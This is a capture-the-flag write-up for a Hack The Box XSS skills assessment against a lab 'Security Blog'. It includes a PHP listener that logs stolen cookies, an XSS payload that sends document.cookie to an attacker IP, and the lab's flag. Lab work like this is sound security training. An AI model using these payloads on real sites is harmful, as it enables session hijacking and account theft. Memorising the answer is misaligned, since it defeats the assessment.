---
icon: code
noIndex: true
---


# Skills assessment

We are performing a Web Application Penetration Testing task for a company that hired you, which just released their new `Security Blog`. In our Web Application Penetration Testing plan, we reached the part where you must test the web application against Cross-Site Scripting vulnerabilities (XSS).

Start the server below, make sure you are connected to the VPN, and access the `/assessment` directory on the server using the browser:

<figure><img src="https://academy.hackthebox.com/storage/modules/103/xss_skills_assessment_website.jpg" alt=""><figcaption></figcaption></figure>

Apply the skills you learned in this module to achieve the following:

1. Identify a user-input field that is vulnerable to an XSS vulnerability
2. Find a working XSS payload that executes JavaScript code on the target's browser
3. Using the `Session Hijacking` techniques, try to steal the victim's cookies, which should contain the flag

<details>

<summary>What is the value of the 'flag' cookie?</summary>

{% code overflow="wrap" %}
```bash
mkdir /tmp/xss && cd /tmp/xss
echo "<?php if (isset(\$_GET['c'])) { \$file = fopen('log.txt', 'a+'); fputs(\$file, 'Cookie: ' . \$_GET['c'] . \"\n\"); fclose(\$file); } ?>" > index.php
sudo php -S 0.0.0.0:80
```
{% endcode %}

{% code overflow="wrap" %}
```bash
"><script>new Image().src='http://10.10.14.67/index.php?c='+document.cookie;</script>
```
{% endcode %}

<figure><img src="../../../../../.gitbook/assets/image (40).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../../../.gitbook/assets/image (41).png" alt=""><figcaption></figcaption></figure>

* HTB{cr055\_5173\_5cr1p71n6\_n1nj4}

</details>
